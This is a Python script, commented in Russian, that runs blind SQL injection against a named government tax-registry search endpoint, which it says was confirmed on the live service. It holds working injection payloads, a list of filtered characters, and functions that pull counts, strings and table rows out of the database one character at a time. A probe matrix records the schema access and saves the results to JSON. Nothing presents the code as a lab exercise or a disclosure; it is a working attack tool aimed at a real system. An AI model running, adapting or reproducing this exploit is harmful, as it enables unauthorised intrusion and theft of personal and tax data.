"""Слепой канал извлечения для F-14 (findPerson, grp.nalog.gov.by).

Оракул (подтверждён на живом сервисе 2026-12-20):

  условие ИСТИННО  → //OK[0,2,1,[...SearchDataResult...,ArrayList...],0,7]
  условие ЛОЖНО   → //EX[2,1,["...ActionException...","По заданным критериям данных не найдено."],0,7]

Канал — подстановка в 14-е поле DTO Search (УНП). Шаблон приложения:
`unp = '{значение}'`, поэтому закрывающую кавычку нужно либо сбалансировать,
либо срезать комментарием `--`. Рабочая форма запроса:

    x' OR (<условие>) --

`--` отсекает хвост запроса (`AND fio LIKE ...`), иначе оператор AND связывает
условие с фильтром ФИО и ложное условие всегда даёт FALSE. При этом `unp = 'x'`
всегда ложно (такого УНП нет), поэтому итог равен именно нашему условию.

Алфавит payload, проверенный пробами: `=`, `IN`, `LIKE`, `BETWEEN`, `OR`,
`SUBSTR`, `ASCII`, `LENGTH`, `COUNT(*)`, `dual`, `ROWNUM`, `IS NOT NULL`,
`SYS_CONTEXT`, `/* */`, `--`. Отброшены приложением: `<`, `>`, `>=`, `<=`,
`||`, `;`.

Модули:
    python3 extract.py oracle "<условие>"          — один замер (True/False)
    python3 extract.py count "<выражение>"         — целое значение
    python3 extract.py text "<выражение>" [макс]   — строка, посимвольно
    python3 extract.py names "<выражение>" [макс]  — список строк (первый столбец)
    python3 extract.py matrix                      — матрица проб → JSON
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from rpc import build_frame, request  # noqa: E402

ROOT = os.path.abspath(os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', '..'))
DATA = os.path.join(ROOT, 'data', 'grp')
FIO = 'Тест Тест Тест'
ALPHABET = [chr(c) for c in range(32, 127)]


def probe_payload(payload, fio=FIO, timeout=45):
    """Один запрос с готовым payload: True/False по виду ответа и время отклика."""
    frame = build_frame(fio, payload)
    st, data, elapsed = request(frame, timeout=timeout)
    text = data.decode('utf8', 'replace')
    if st != 200 or '//OK[' not in text:
        return False, elapsed, st, len(data)
    return True, elapsed, st, len(data)


def probe(condition, fio=FIO, timeout=45):
    """То же, но условие оборачивается в рабочий шаблон payload."""
    return probe_payload("x' OR (%s) --" % condition, fio=fio, timeout=timeout)


def oracle(condition):
    """True/False с одним повтором при сомнительном результате."""
    ok, elapsed, st, size = probe(condition)
    if elapsed > 0.9:
        return ok, elapsed
    ok2, elapsed2, st2, size2 = probe(condition)
    return ok or ok2, max(elapsed, elapsed2)


def count_value(expr, lo=0, hi=1 << 20):
    """Целое значение выражения: двоичный поиск через BETWEEN."""
    if oracle('(%s) BETWEEN %d AND %d' % (expr, lo, hi))[0]:
        pass
    while lo < hi:
        mid = (lo + hi) // 2
        if oracle('(%s) BETWEEN %d AND %d' % (expr, lo, mid))[0]:
            hi = mid
        else:
            lo = mid + 1
    return lo


def _split_candidates(chars):
    """Разбить набор кандидатов на группы по 40 символов."""
    return [chars[i:i + 40] for i in range(0, len(chars), 40)]


def _in_list(values):
    """Список значений для IN: одинарная кавычка экранируется удвоением."""
    return ','.join("'%s'" % v.replace("'", "''") for v in values)


def _char_at(expr, pos, alphabet):
    """Символ в позиции pos выражения: IN по алфавиту + сужение пополам."""
    for group in _split_candidates(alphabet):
        ok, _el, _st, _sz = probe("SUBSTR(%s,%d,1) IN (%s)" % (expr, pos, _in_list(group)))
        if not ok:
            continue
        lo, hi = 0, len(group) - 1
        while lo < hi:
            mid = (lo + hi) // 2
            ok, _el, _st, _sz = probe(
                "SUBSTR(%s,%d,1) IN (%s)" % (expr, pos, _in_list(group[lo:mid + 1])))
            if ok:
                hi = mid
            else:
                lo = mid + 1
        return group[lo]
    return None


def text_value(expr, maxlen=64, workers=4):
    """Строка из выражения: позиции вытягиваются параллельно."""
    with ThreadPoolExecutor(max_workers=workers) as pool:
        found = list(pool.map(lambda p: _char_at(expr, p, ALPHABET), range(1, maxlen + 1)))
    out = []
    for ch in found:
        if ch is None:
            break
        out.append(ch)
    return ''.join(out)


def names_value(expr, maxlen=64, limit=20):
    """Список значений: первая колонка выборки, до limit строк."""
    total = count_value('(SELECT COUNT(*) FROM (%s))' % expr)
    print('строк в выборке: %d' % total, flush=True)
    rows = []
    for n in range(1, min(total, limit) + 1):
        row = text_value('(SELECT %s FROM (%s) WHERE ROWNUM=%d)' % (
            expr.replace('SELECT ', '', 1).split(' FROM ')[0] if expr.upper().startswith('SELECT ') else expr,
            expr, n), maxlen)
        rows.append(row)
    return rows


def cmd_oracle(condition):
    ok, elapsed, st, size = probe(condition)
    print('условие: %s' % condition)
    print('результат: %s   %.2fs   HTTP %s   %d B' % ('ИСТИНА' if ok else 'ЛОЖЬ', elapsed, st, size))
    return ok


def cmd_count(expr):
    value = count_value(expr)
    print('%s = %d' % (expr, value))
    return value


def cmd_text(expr, maxlen):
    value = text_value(expr, maxlen)
    print('%s = %r' % (expr, value))
    return value


MATRIX = [
    # (подпись, payload, ожидание)
    ('baseline: несуществующий УНП', '111111111', 'ложь'),
    ('базовый шаблон: закрываем кавычку комментарием', "x' OR 1=1 --", 'истина'),
    ("условие с '1'='1' (связывается с фильтром ФИО)", "x' OR '1'='1", 'ложь'),
    ('числовой OR без кавычек', "x' OR 1=1 OR '1'='1", 'истина'),
    ('AND вместо OR', "x' AND '1'='1", 'ложь'),
    ('непарная кавычка', "x' OR 1=1'", 'ошибка'),
    ('подзапрос dual = 1', "x' OR (SELECT 1 FROM dual)=1 --", 'истина'),
    ('подзапрос dual = 2', "x' OR (SELECT 1 FROM dual)=2 --", 'ложь'),
    ('COUNT(*) из dual = 1', "x' OR (SELECT COUNT(*) FROM dual)=1 --", 'истина'),
    ('оператор > отброшен', "x' OR 1>0 OR '1'='1", 'ошибка'),
    ('оператор >= отброшен', "x' OR 1>=1 OR '1'='1", 'ошибка'),
    ('оператор < отброшен', "x' OR 1<2 OR '1'='1", 'ошибка'),
    ('конкатенация || отброшена', "x' OR 'a'||'b'='ab'", 'ошибка'),
    ('точка с запятой отброшена', "x' OR 1=1; OR '1'='1", 'ошибка'),
    ('IN со списком', "x' OR 2 IN (2) --", 'истина'),
    ('IN со списком (нет)', "x' OR 2 IN (3) --", 'ложь'),
    ('SUBSTR работает', "x' OR SUBSTR('abc',1,1)='a' --", 'истина'),
    ('ASCII работает', "x' OR ASCII('A')=65 --", 'истина'),
    ('LENGTH работает', "x' OR LENGTH('a')=1 --", 'истина'),
    ('BETWEEN работает', "x' OR 1 BETWEEN 0 AND 2 --", 'истина'),
    ('LIKE работает', "x' OR 'a' LIKE 'a' --", 'истина'),
    ('ROWNUM доступен', "x' OR (SELECT 1 FROM dual WHERE ROWNUM=1)=1 --", 'истина'),
    ('SYS_CONTEXT доступен', "x' OR SYS_CONTEXT('USERENV','CURRENT_SCHEMA') IS NOT NULL --", 'истина'),
    ('USER_TABLES доступен (62 таблицы)', "x' OR (SELECT COUNT(*) FROM USER_TABLES) IN (62) --", 'истина'),
]


def cmd_matrix(out=None):
    rows = []
    for label, payload, expect in MATRIX:
        frame = build_frame(FIO, payload)
        st, data, elapsed = request(frame, timeout=45)
        text = data.decode('utf8', 'replace')
        if st != 200:
            kind = 'ошибка сервера'
        elif '//OK[' in text:
            kind = 'истина'
        elif 'ActionException' in text:
            kind = 'ложь'
        else:
            kind = 'прочее'
        row = {'label': label, 'payload': payload, 'expected': expect,
               'observed': kind, 'seconds': round(elapsed, 2), 'bytes': len(data)}
        rows.append(row)
        print('%-52s %-16s ожид. %-8s получено %-8s %5.2fs %5d B'
              % (label, payload[:16], expect, kind, elapsed, len(data)), flush=True)
    doc = {'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
           'target': 'https://grp.nalog.gov.by/findPerson/dispatch/SearchDataAction',
           'method': 'GWT-RPC, поле УНП (14-е значение DTO Search)',
           'oracle': {'true': '//OK[...] — условие истинно', 'false': '//EX[...] ActionException — условие ложно'},
           'rows': rows}
    out = out or os.path.join(DATA, 'matrix.json')
    os.makedirs(DATA, exist_ok=True)
    with open(out, 'w', encoding='utf8') as fh:
        json.dump(doc, fh, ensure_ascii=False, indent=1)
    print('записан', out)
    return doc


def main():
    if len(sys.argv) < 2:
        print(__doc__)
        return
    cmd = sys.argv[1]
    if cmd == 'oracle':
        cmd_oracle(sys.argv[2] if len(sys.argv) > 2 else '(SELECT 1 FROM dual)=1')
    elif cmd == 'count':
        cmd_count(sys.argv[2] if len(sys.argv) > 2 else 'SELECT COUNT(*) FROM USER_TABLES')
    elif cmd == 'text':
        cmd_text(sys.argv[2] if len(sys.argv) > 2 else "SELECT SYS_CONTEXT('USERENV','CURRENT_SCHEMA') FROM dual",
                 int(sys.argv[3]) if len(sys.argv) > 3 else 32)
    elif cmd == 'matrix':
        cmd_matrix(sys.argv[2] if len(sys.argv) > 2 else None)
    else:
        print(__doc__)


if __name__ == '__main__':
    main()
